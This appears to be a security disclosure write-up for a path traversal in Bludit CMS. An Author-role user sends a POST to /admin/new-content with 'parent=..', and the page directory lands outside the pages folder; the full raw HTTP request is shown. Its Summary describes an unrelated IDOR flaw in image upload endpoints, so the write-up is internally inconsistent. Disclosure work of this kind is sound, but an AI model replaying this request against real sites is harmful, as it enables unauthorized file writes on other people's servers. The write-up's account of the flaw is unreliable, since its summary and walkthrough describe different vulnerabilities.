# bludit-page-parent-path-traversal-arbitrary-file-write


## Summary

Bludit through 3.22.0, and 4.0.0-alpha-1, has an Insecure Direct Object Reference (IDOR) / missing authorization vulnerability in the image AJAX endpoints /admin/ajax/list-images, /admin/ajax/upload-images and /admin/ajax/delete-image. When the default IMAGE_RESTRICT setting is enabled, these endpoints use the page uuid supplied in the request to access bl-content/uploads/pages/<uuid>/ without checking that the page belongs to the caller. An authenticated user with the Author role can list, upload files to, and delete files from the media of any other user's page, including administrators' pages. Uploaded files are publicly served from the site.

## Disclosure & Acknowledgment

A security advisory reporting this vulnerability was sent to the Bludit developers on November 11, 2026, following the project's [Security Policy](https://github.com/bludit/bludit/security).

However, I have not received any response or acknowledgment of my vulnerability report.

Proof:

![Evidence](evidence/image14.png)


## Walkthrough

> Endpoint: POST /admin/new-content

> Preconditions: logged in as author; Settings -> SEO -> Extreme friendly URL = disabled (extremeFriendly=false).

![Image 1](evidence/image1.png)

Disable Allow Unicode under EXTREME FRIENDLY URL

![Image 2](evidence/image2.png)

```
POST /admin/new-content HTTP/1.1
Host: 127.0.0.1:8090
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 438
Origin: http://127.0.0.1:8090
Connection: keep-alive
Referer: http://127.0.0.1:8090/admin/new-content
Cookie: BLUDIT-KEY=3f25214cc6ecb0f1ab5b322978b31fb8
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i

tokenCSRF=8ed22ce1210efd280764395704124f98bf1b4e51c2b6705cfe0e7f5159a6726792f6377cf2dd5469368c14f2b685ed02492300006f11c92940daa26d236518e6&uuid=1a892a69a01884edfa95ac9e147a51ab&type=published&coverImage=&content=%3Cp%3Etraversaltest%3C%2Fp%3E&category=&description=&date=2026-11-11+13%3A18%3A32&typeSelector=published&position=4&tags=&template=&externalCoverImage=&slug=pwned&noindex=0&nofollow=0&noarchive=0&title=pathtraversal&parent=..
```

![Image 3](evidence/image3.png)

the default directory is :  /var/www/bludit/bl-content/pages


![Image 4](evidence/image4.png)

If we list : /var/www/bludit/bl-content/

![Image 5](evidence/image5.png)

we can find that the path was traversed.

![Image 6](evidence/image6.png)
